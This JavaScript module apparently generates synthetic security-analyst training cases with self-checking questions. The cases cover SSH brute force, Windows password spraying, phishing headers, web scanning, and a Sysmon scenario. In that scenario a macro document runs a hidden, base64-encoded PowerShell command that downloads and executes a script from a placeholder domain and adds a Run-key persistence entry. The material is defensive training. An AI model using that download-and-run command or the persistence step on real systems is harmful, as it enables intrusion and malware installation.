/* Casos prácticos generados: datos sintéticos distintos en cada intento y respuestas que se comprueban solas.
   No hay nada que memorizar: la única forma de acertar es analizar los datos.
   Todas las IP son de rangos reservados para documentación (RFC 5737) o privadas; nada es real. */

import { GEN2, BY_MOD2 } from './cases2.js';
function rng(seed) { let a = seed >>> 0; return () => { a |= 0; a = a + 0x6D2B79F5 | 0; let t = Math.imul(a ^ a >>> 15, 1 | a); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; }; }
function kit(seed) {
  const r = rng(seed), int = (a, b) => a + Math.floor(r() * (b - a + 1)), pick = a => a[int(0, a.length - 1)];
  const shuffle = a => { a = [...a]; for (let i = a.length - 1; i > 0; i--) { const j = int(0, i); [a[i], a[j]] = [a[j], a[i]]; } return a; };
  const used = new Set();
  const pub = () => { let ip; do { ip = `${pick(['203.0.113', '198.51.100', '192.0.2'])}.${int(2, 250)}`; } while (used.has(ip)); used.add(ip); return ip; };
  const priv = () => `10.${int(0, 20)}.${int(1, 60)}.${int(10, 240)}`;
  const p2 = n => String(n).padStart(2, '0'), hms = s => `${p2(Math.floor(s / 3600) % 24)}:${p2(Math.floor(s / 60) % 60)}:${p2(s % 60)}`;
  return { r, int, pick, shuffle, pub, priv, p2, hms };
}
const norm = s => String(s ?? '').trim().toLowerCase().replace(/^["'`]+|["'`.]+$/g, '');
const same = a => v => norm(v) === norm(a);
const num = a => v => Number(String(v).replace(/[^\d-]/g, '')) === a && /\d/.test(String(v));

/* ---------- 1. Fuerza bruta por SSH en auth.log ---------- */
function auth(seed, o = {}) {
  const k = kit(seed), host = k.pick(['srv-web01', 'bastion-02', 'db-prod-03', 'git-01']), day = `${k.pick(['Mar', 'Apr', 'May', 'Oct'])} ${k.p2(k.int(3, 27))}`;
  const users = ['root', 'admin', 'deploy', 'backup', 'jenkins', 'oracle', 'test', 'ubuntu', 'postgres', 'git'];
  const attacker = o.attacker || k.pub(), victim = k.pick(['deploy', 'backup', 'jenkins', 'admin', 'git']), fails = k.int(38, 86), ev = [];
  let t = k.int(1, 4) * 3600 + k.int(0, 3000);
  const line = (s, msg) => ({ s, l: `${day} ${k.hms(s)} ${host} sshd[${k.int(900, 9999)}]: ${msg}` });
  for (let i = 0; i < fails; i++) { t += k.int(1, 4); const u = i > fails - 6 ? victim : k.pick(users); ev.push(line(t, `Failed password for ${users.indexOf(u) > 6 ? 'invalid user ' : ''}${u} from ${attacker} port ${k.int(40000, 60999)} ssh2`)); }
  t += k.int(2, 6); const okAt = t; ev.push(line(t, `Accepted password for ${victim} from ${attacker} port ${k.int(40000, 60999)} ssh2`));
  ev.push(line(t + 1, `pam_unix(sshd:session): session opened for user ${victim}(uid=${k.int(1001, 1020)}) by (uid=0)`));
  for (let n = 0; n < 4; n++) { let ip; do { ip = k.pub(); } while (ip === attacker); const c = k.int(2, 7); let s = k.int(0, 6) * 3600 + k.int(0, 3500); for (let i = 0; i < c; i++) { s += k.int(20, 400); ev.push(line(s, `Failed password for ${k.pick(users)} from ${ip} port ${k.int(40000, 60999)} ssh2`)); } }
  for (let n = 0; n < 5; n++) { const s = k.int(0, 7) * 3600 + k.int(0, 3500); ev.push(line(s, `Accepted publickey for ${k.pick(['deploy', 'git'])} from ${k.priv()} port ${k.int(40000, 60999)} ssh2: ED25519 SHA256:${Math.floor(k.r() * 1e12).toString(36)}`)); }
  const d = o.d || 1; let decoy = '';
  for (let i = 0; i < 30 * (d - 1); i++) { const s = k.int(0, 7) * 3600 + k.int(0, 3500); ev.push(line(s, `Accepted publickey for ${k.pick(['deploy', 'git'])} from ${k.priv()} port ${k.int(40000, 60999)} ssh2: ED25519 SHA256:${Math.floor(k.r() * 1e12).toString(36)}`)); }
  if (d >= 3) { do { decoy = k.pub(); } while (decoy === attacker); let s = k.int(5, 6) * 3600; for (let i = 0; i < fails - 12; i++) { s += k.int(1, 5); ev.push(line(s, `Failed password for invalid user ${k.pick(['pi', 'ftpuser', 'guest', 'user1'])} from ${decoy} port ${k.int(40000, 60999)} ssh2`)); } }
  ev.sort((a, b) => a.s - b.s);
  return { kind: 'auth', facts: { decoy, attacker, victim, fails, time: k.hms(okAt), host }, title: 'Alguien ha entrado por SSH', intro: `Salta una alerta de inicio de sesión inusual en ${host}. Tienes su auth.log de la madrugada.`,
    files: [{ name: 'auth.log', text: ev.map(e => e.l).join('\n') }],
    questions: [
      { q: '¿Desde qué IP se hizo el ataque de fuerza bruta?', ok: same(attacker), hint: 'Cuenta los «Failed password» por IP: una destaca mucho sobre las demás.' },
      { q: '¿Cuántos intentos fallidos hizo esa IP?', ok: num(fails), hint: 'Filtra por esa IP y por «Failed password», y cuenta las líneas.' },
      { q: '¿Con qué usuario consiguió entrar?', ok: same(victim), hint: 'Busca «Accepted password» desde esa misma IP.' },
      { q: '¿A qué hora entró? (HH:MM:SS)', ok: same(k.hms(okAt)), hint: 'Es la hora de la línea «Accepted password» del atacante.' },
      ...(d >= 4 ? [{ q: '¿Qué otra IP hizo fuerza bruta, pero sin conseguir entrar?', ok: same(decoy), hint: 'Muchos fallos y ningún «Accepted password».' }] : [])
    ] };
}

/* ---------- 2. Password spraying y cuenta nueva en eventos de Windows ---------- */
function winlogon(seed, o = {}) {
  const k = kit(seed), dom = k.pick(['CORP', 'ACME', 'LAB']), day = `2026-${k.p2(k.int(2, 11))}-${k.p2(k.int(3, 26))}`;
  const people0 = k.shuffle(['a.garcia', 'm.lopez', 'j.ruiz', 'c.navarro', 'l.ortega', 'p.vidal', 's.molina', 'r.campos', 'e.santos', 'n.prieto', 'd.ferrer', 't.blanco', 'svc_backup', 'svc_sql']);
  const people = o.victim ? [o.victim, ...people0.filter(x => x !== o.victim)] : people0;
  const src = o.src || k.priv(), tried = people.slice(0, k.int(7, 11)), victim = o.victim || k.pick(tried), newAcc = k.pick(['helpdesk2', 'svc_update', 'soporte_it', 'adm_tmp']), group = k.pick(['Administrators', 'Domain Admins', 'Remote Desktop Users']);
  const ev = []; let t = k.int(8, 10) * 3600;
  const row = (s, id, acc, lt, ip, ws, d) => ({ s, l: `${day}T${k.hms(s)},${id},${dom}\\${acc},${lt},${ip},${ws},${d}` });
  for (let i = 0; i < 40; i++) { const s = k.int(7, 17) * 3600 + k.int(0, 3599), u = k.pick(people); ev.push(row(s, 4624, u, k.pick([2, 3, 3, 10]), k.priv(), `PC-${k.int(100, 399)}`, 'An account was successfully logged on')); }
  for (let i = 0; i < 9; i++) { const s = k.int(7, 17) * 3600 + k.int(0, 3599); ev.push(row(s, 4625, k.pick(people), 2, k.priv(), `PC-${k.int(100, 399)}`, 'An account failed to log on (bad password)')); }
  for (const u of k.shuffle(tried)) { t += k.int(2, 9); if (u !== victim) ev.push(row(t, 4625, u, 3, src, 'WKS-UNKNOWN', 'An account failed to log on (bad password)')); }
  t += k.int(3, 9); ev.push(row(t, 4624, victim, 3, src, 'WKS-UNKNOWN', 'An account was successfully logged on'));
  t += k.int(60, 400); ev.push(row(t, 4720, newAcc, '-', src, 'DC01', `A user account was created by ${dom}\\${victim}`));
  t += k.int(5, 40); ev.push(row(t, 4732, newAcc, '-', src, 'DC01', `A member was added to a security-enabled local group: ${group}`));
  const d = o.d || 1; let noisy = '', noisyIp = '';
  for (let i = 0; i < 40 * (d - 1); i++) { const s = k.int(7, 17) * 3600 + k.int(0, 3599), u = k.pick(people); ev.push(row(s, 4624, u, k.pick([2, 3, 3, 10]), k.priv(), `PC-${k.int(100, 399)}`, 'An account was successfully logged on')); }
  if (d >= 3) { noisy = k.pick(people.filter(p => p !== victim)); do { noisyIp = k.priv(); } while (noisyIp === src); let s = k.int(11, 13) * 3600; for (let i = 0; i < 26; i++) { s += 300; ev.push(row(s, 4625, noisy, 3, noisyIp, 'SRV-TAREAS', 'An account failed to log on (password expired)')); } }
  ev.sort((a, b) => a.s - b.s);
  return { kind: 'winlogon', facts: { noisy, noisyIp, src, victim, newAcc, group }, title: 'Muchos fallos de inicio de sesión', intro: 'El SIEM marca un pico de eventos 4625 en el dominio. Esta es la exportación del registro de seguridad de ese día.',
    files: [{ name: 'security.csv', text: 'TimeCreated,EventID,Account,LogonType,SourceIP,Workstation,Detail\n' + ev.map(e => e.l).join('\n') }],
    questions: [
      { q: '¿Desde qué IP se probaron contraseñas contra muchas cuentas?', ok: same(src), hint: 'Agrupa los 4625 por SourceIP: las normales tienen uno o dos, una tiene muchos.' },
      { q: '¿Qué cuenta acabó comprometida? (sin el dominio)', ok: v => norm(v).replace(/^.*\\/, '') === victim, hint: 'Busca un 4624 desde esa misma IP.' },
      { q: '¿Qué cuenta nueva se creó después?', ok: v => norm(v).replace(/^.*\\/, '') === newAcc, hint: 'El evento 4720 registra la creación de cuentas.' },
      { q: '¿A qué grupo se añadió esa cuenta?', ok: same(group), hint: 'El evento 4732 indica el grupo.' },
      ...(d >= 4 ? [{ q: '¿Qué cuenta genera muchos fallos sin ser un ataque? (sin el dominio)', ok: v => norm(v).replace(/^.*\\/, '') === noisy, hint: 'Siempre la misma cuenta, el mismo equipo y un ritmo fijo: una tarea con la contraseña caducada.' }] : [])
    ] };
}

/* ---------- 3. Documento que lanza PowerShell, en Sysmon ---------- */
function sysmon(seed, o = {}) {
  const k = kit(seed), short = o.user || k.pick(['a.garcia', 'm.lopez', 'j.ruiz', 'c.navarro', 'l.ortega']), user = `CORP\\${short}`, office = k.pick(['WINWORD.EXE', 'EXCEL.EXE', 'OUTLOOK.EXE']);
  const domain = o.domain || `${k.pick(['cdn', 'update', 'static', 'files'])}-${k.pick(['sync', 'cloud', 'portal', 'assets'])}${k.int(10, 99)}.example`, drop = `${k.pick(['svchost32', 'OneDriveSync', 'winupdate', 'chromeupd'])}.exe`, c2 = k.pub();
  const cmd = `IEX (New-Object Net.WebClient).DownloadString('http://${domain}/${k.pick(['a', 'x', 'up', 'p'])}${k.int(10, 99)}.ps1')`;
  const b64 = btoa([...cmd].map(c => c + '\0').join(''));
  const ev = []; let t = k.int(9, 15) * 3600 + k.int(0, 3000);
  const row = (s, id, u, par, img, cl) => ({ s, l: `${k.hms(s)} | ${id} | ${u} | ${par} | ${img} | ${cl}` });
  const noise = [['explorer.exe', 'chrome.exe', '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer'], ['services.exe', 'svchost.exe', 'C:\\Windows\\System32\\svchost.exe -k netsvcs -p'], ['explorer.exe', 'Teams.exe', '"C:\\Users\\Public\\Teams\\Teams.exe"'], ['explorer.exe', 'powershell.exe', 'powershell.exe -File C:\\Scripts\\inventario.ps1'], ['cmd.exe', 'ipconfig.exe', 'ipconfig /all'], ['explorer.exe', 'notepad.exe', 'notepad.exe C:\\Users\\Public\\notas.txt']];
  for (let i = 0; i < 26; i++) { const n = k.pick(noise), s = k.int(8, 17) * 3600 + k.int(0, 3599); ev.push(row(s, 1, k.pick([user, 'CORP\\svc_inventario', 'NT AUTHORITY\\SYSTEM']), n[0], n[1], n[2])); }
  ev.push(row(t, 1, user, 'explorer.exe', office, `"C:\\Program Files\\Microsoft Office\\root\\Office16\\${office}" /n "C:\\Users\\Public\\Downloads\\factura_${k.int(1000, 9999)}.docm"`));
  t += k.int(4, 20); ev.push(row(t, 1, user, office, 'powershell.exe', `powershell.exe -nop -w hidden -enc ${b64}`));
  t += k.int(1, 4); ev.push(row(t, 3, user, '-', 'powershell.exe', `Network connection: ${c2}:${k.pick([443, 8080, 8443])}`));
  t += k.int(1, 6); ev.push(row(t, 11, user, '-', 'powershell.exe', `File created: C:\\Users\\Public\\AppData\\Roaming\\${drop}`));
  t += k.int(1, 6); ev.push(row(t, 13, user, '-', drop, `Registry value set: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater`));
  const d = o.d || 1;
  for (let i = 0; i < 26 * (d - 1); i++) { const n = k.pick(noise), s = k.int(8, 17) * 3600 + k.int(0, 3599); ev.push(row(s, 1, k.pick([user, 'CORP\\svc_inventario', 'NT AUTHORITY\\SYSTEM']), n[0], n[1], n[2])); }
  if (d >= 3) for (let i = 0; i < 4; i++) ev.push(row(k.int(8, 17) * 3600 + k.int(0, 3599), 1, 'CORP\\svc_despliegue', 'CcmExec.exe', 'powershell.exe', `powershell.exe -NoProfile -enc ${btoa([...`Get-HotFix | Export-Csv C:\\Inv\\parches${i}.csv`].map(c => c + '\0').join(''))}`));
  ev.sort((a, b) => a.s - b.s);
  return { kind: 'sysmon', facts: { user: short, office, domain, drop, c2 }, title: 'PowerShell que no debería estar ahí', intro: 'El EDR avisa de un PowerShell oculto en un puesto de usuario. Estos son los eventos de Sysmon de ese equipo.',
    files: [{ name: 'sysmon.txt', text: 'UtcTime | EventID | User | ParentImage | Image | Detalle\n' + ev.map(e => e.l).join('\n') }],
    questions: [
      { q: '¿Qué programa lanzó el PowerShell sospechoso?', ok: same(office), hint: 'Mira ParentImage en la línea con «-enc». No todos los PowerShell del log son maliciosos.' },
      { q: '¿A qué dominio pide el script? (decodifica el comando)', ok: v => norm(v).replace(/^https?:\/\//, '').replace(/\/.*$/, '') === domain, hint: 'Lo que sigue a «-enc» es Base64 de texto UTF-16LE.' },
      { q: '¿Qué archivo ejecutable dejó en disco?', ok: same(drop), hint: 'El evento 11 registra la creación de archivos.' },
      { q: '¿Con qué IP se comunicó?', ok: same(c2), hint: 'El evento 3 registra las conexiones de red.' },
      ...(d >= 4 ? [{ q: '¿Qué cuenta ejecuta PowerShell codificado de forma legítima? (sin el dominio)', ok: v => norm(v).replace(/^.*\\/, '') === 'svc_despliegue', hint: 'Decodifica también los otros «-enc» y mira qué proceso los lanza.' }] : [])
    ] };
}

/* ---------- 4. Cabeceras de un correo sospechoso ---------- */
function phish(seed, o = {}) {
  const k = kit(seed), b = k.pick([['Microsoft 365', 'microsoft.com', 'micros0ft-365.example'], ['PayPal', 'paypal.com', 'paypa1-secure.example'], ['Correos', 'correos.es', 'correos-envio.example'], ['Netflix', 'netflix.com', 'netfl1x-cuenta.example'], ['Agencia Tributaria', 'agenciatributaria.gob.es', 'agencia-tributaria-sede.example']]);
  const sender = `${k.pick(['mailer', 'smtp', 'out', 'send'])}${k.int(10, 99)}.${k.pick(['bulkpost', 'fastmail-relay', 'mx-campaign'])}.example`, ip = k.pub(), reply = `${k.pick(['soporte', 'atencion', 'verify'])}${k.int(10, 99)}@${k.pick(['mailbox', 'inbox-secure'])}.example`;
  const spf = k.pick(['fail', 'softfail']), link = `${k.pick(['login', 'secure', 'acceso'])}.${b[2]}`, id = Math.floor(k.r() * 1e10).toString(36);
  const text = [`Return-Path: <bounce-${id}@${sender}>`,
    `Received: from mx.empresa.example (mx.empresa.example [10.20.0.5]) by buzon.empresa.example; ${k.hms(k.int(30000, 60000))} +0100`,
    `Received: from ${sender} (${sender} [${ip}]) by mx.empresa.example with ESMTPS id ${id}; ${k.hms(k.int(30000, 60000))} +0100`,
    `Authentication-Results: mx.empresa.example; spf=${spf} smtp.mailfrom=${sender}; dkim=none; dmarc=fail header.from=${b[2]}`,
    `From: "${b[0]} Soporte" <no-reply@${b[2]}>`, `Reply-To: ${reply}`, 'To: usuario@empresa.example',
    `Subject: ${k.pick(['Acción requerida: verifique su cuenta', 'Su cuenta será suspendida en 24 horas', 'Tiene un paquete pendiente de entrega', 'Devolución pendiente: confirme sus datos'])}`,
    `Message-ID: <${id}@${sender}>`, 'MIME-Version: 1.0', 'Content-Type: text/html; charset=UTF-8', '',
    `<p>Estimado cliente, hemos detectado actividad inusual.</p>`, `<p><a href="https://${link}/${k.pick(['verify', 'auth', 'sesion'])}?id=${id}">https://www.${b[1]}/seguridad</a></p>`].join('\n');
  const d = o.d || 1; let fake = '', body = text;
  if (d >= 3) { do { fake = k.pub(); } while (fake === ip); body = text.replace('\nAuthentication-Results:', `\nReceived: from mail-out.${b[1]} (mail-out.${b[1]} [${fake}]) by ${sender} with ESMTPS id ${id}x; ${k.hms(k.int(20000, 29999))} +0100\nAuthentication-Results:`); }
  return { kind: 'phish', facts: { fake, ip, spf, link, reply, brand: b[0] }, title: '¿Es phishing?', intro: 'Un usuario reenvía este correo al SOC preguntando si es legítimo. Tienes el mensaje con sus cabeceras.',
    files: [{ name: 'correo.eml', text: body }],
    questions: [
      { q: '¿Desde qué IP se entregó el correo a tu servidor?', ok: same(ip), hint: 'Las cabeceras Received se leen de abajo arriba; busca la que viene de fuera.' },
      { q: '¿Qué resultado dio SPF?', ok: same(spf), hint: 'Está en Authentication-Results.' },
      { q: '¿A qué dominio lleva de verdad el enlace?', ok: v => { const n = norm(v).replace(/^https?:\/\//, '').replace(/\/.*$/, ''); return n === link || n === b[2]; }, hint: 'Compara el texto visible del enlace con su href.' },
      { q: '¿A qué dirección irían las respuestas del usuario?', ok: same(reply), hint: 'Reply-To manda sobre From al responder.' },
      ...(d >= 3 ? [{ q: '¿Qué IP aparece en una cabecera Received que no puedes dar por buena?', ok: same(fake), hint: 'Solo son fiables las cabeceras que añadió tu propio servidor; las de abajo las escribe quien envía.' }] : [])
    ] };
}

/* ---------- 5. Escáner y descarga en un log web (para practicar consultas de SIEM) ---------- */
function web(seed, o = {}) {
  const k = kit(seed), day = `2026-${k.p2(k.int(2, 11))}-${k.p2(k.int(3, 26))}`, scanner = o.scanner || k.pub(), agent = k.pick(['sqlmap/1.8.4#stable (https://sqlmap.org)', 'Mozilla/5.0 (compatible; Nikto/2.5.0)', 'gobuster/3.6', 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)']);
  const loot = k.pick(['/backup/db_2026.sql.gz', '/admin/export/usuarios.csv', '/.git/config.bak.zip', '/old/site-backup.tar.gz']);
  const normalUA = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) Safari/605.1.15', 'Mozilla/5.0 (X11; Linux x86_64) Firefox/127.0', 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5) Mobile/15E148'];
  const pages = ['/', '/productos', '/contacto', '/blog', '/login', '/static/app.js', '/static/site.css', '/api/precios'], probes = ['/admin', '/wp-login.php', '/.env', '/phpmyadmin', '/config.php', '/server-status', '/backup', '/.git/HEAD', '/api/v1/users', '/test', '/old', '/shell.php'];
  const ev = []; let n404 = 0; const clients = Array.from({ length: 11 }, () => { let ip; do { ip = k.pub(); } while (ip === scanner); return ip; });
  const row = (s, ip, m, uri, st, by, ua) => { if (st === 404) n404++; ev.push({ s, l: `${day}T${k.hms(s)},${ip},${m},${uri},${st},${by},"${ua}"` }); };
  for (let i = 0; i < 85; i++) { const s = k.int(8, 20) * 3600 + k.int(0, 3599), miss = k.r() < .06; row(s, k.pick(clients), k.pick(['GET', 'GET', 'GET', 'POST']), miss ? `/img/${k.int(1, 99)}.png` : k.pick(pages), miss ? 404 : 200, k.int(300, 48000), k.pick(normalUA)); }
  let t = k.int(1, 5) * 3600 + k.int(0, 3000); const reqs = k.int(48, 74);
  for (let i = 0; i < reqs; i++) { t += k.int(1, 3); const hit = k.r() < .12; row(t, scanner, 'GET', k.pick(probes) + (k.r() < .4 ? `?id=${k.int(1, 99)}` : ''), hit ? k.pick([301, 403]) : 404, k.int(150, 900), agent); }
  t += k.int(5, 30); const big = k.int(18_000_000, 96_000_000); row(t, scanner, 'GET', loot, 200, big, agent);
  const d = o.d || 1;
  for (let i = 0; i < 85 * (d - 1); i++) { const s = k.int(8, 20) * 3600 + k.int(0, 3599), miss = k.r() < .06; row(s, k.pick(clients), k.pick(['GET', 'GET', 'GET', 'POST']), miss ? `/img/${k.int(1, 99)}.png` : k.pick(pages), miss ? 404 : 200, k.int(300, 48000), k.pick(normalUA)); }
  const n403 = ev.filter(e => e.l.includes(`,${scanner},`) && /,403,\d+,"/.test(e.l)).length;
  ev.sort((a, b) => a.s - b.s);
  return { kind: 'web', facts: { scanner, agent, loot, n404 }, title: 'Tráfico raro contra la web', intro: 'Este es el log de acceso del servidor web de un día. Analízalo como quieras: a mano, con grep o cargándolo en tu SIEM.',
    files: [{ name: 'access.csv', text: 'time,src_ip,method,uri,status,bytes,user_agent\n' + ev.map(e => e.l).join('\n') }],
    questions: [
      { q: '¿Qué IP hizo más peticiones?', ok: same(scanner), hint: 'En SPL: stats count by src_ip | sort -count. Con la terminal: cut, sort y uniq -c.' },
      { q: '¿Cuántas respuestas 404 hay en total?', ok: num(n404), hint: 'Filtra status=404 y cuenta.' },
      { q: '¿Qué herramienta usó? (una palabra de su user agent)', ok: v => { const n = norm(v); return n.length >= 4 && agent.toLowerCase().includes(n); }, hint: 'Mira el user_agent de esa IP.' },
      { q: '¿Qué archivo consiguió descargar?', ok: v => { const n = norm(v); return n === loot || n === loot.split('/').pop(); }, hint: 'Busca sus respuestas 200 y ordena por bytes.' },
      ...(d >= 3 ? [{ q: '¿Cuántas respuestas 403 recibió esa IP?', ok: num(n403), hint: 'Filtra por su IP y por status=403.' }] : [])
    ] };
}

const GEN = { auth, winlogon, sysmon, phish, web, ...GEN2 };
const BY_STEP = { z09: 'auth', s05: 'winlogon', s06: 'winlogon', s07: 'sysmon', s08: 'sysmon', s09: 'sysmon', s19: 'auth', s20: 'phish', s21: 'phish', s22: 'auth',
  't-linux-logs': 'auth', 't-auditd': 'auth', 't-win-auth': 'winlogon', 't-ad-events': 'winlogon', 't-ps-logging': 'sysmon', 't-lolbins': 'sysmon', 't-persist-reg': 'sysmon',
  't-mailproto': 'phish', 't-phish-adv': 'phish', 't-bec': 'phish', 't-url-analysis': 'phish', 't-det-brute': 'winlogon', 't-acct-comp': 'winlogon' };
const BY_MOD = { m2: ['winlogon', 'sysmon', 'auth'], m4: ['web'], m5: ['phish', 'auth'], ...BY_MOD2 };

/* Qué tipo de caso le toca a un paso (null si su módulo aún no tiene casos) */
export function kindFor(id, mod) {
  if (BY_STEP[id]) return BY_STEP[id];
  if (mod === 'm0') return id === 'z05' ? 'zero' : null; /* el resto del módulo cero aún no ha dado lo que pide el caso */
  const l = BY_MOD[mod]; if (!l) return null;
  let h = 0; for (const c of String(id)) h = (h * 31 + c.charCodeAt(0)) >>> 0;
  return l[h % l.length];
}
/* d: dificultad 1-4. Los casos nuevos cambian de volumen y de preguntas; en todos, a partir de 3 no hay pistas. */
export const build = (kind, seed, d = 1, o = {}) => { if (!GEN[kind]) return null; const c = GEN[kind](seed, { ...o, d }); if (c) c.d = Math.max(1, Math.min(4, d)); return c; };
export const KINDS = Object.keys(GEN);
export const newSeed = () => Math.floor(Math.random() * 2 ** 31);

export const kindsOf = mod => BY_MOD[mod] || [];
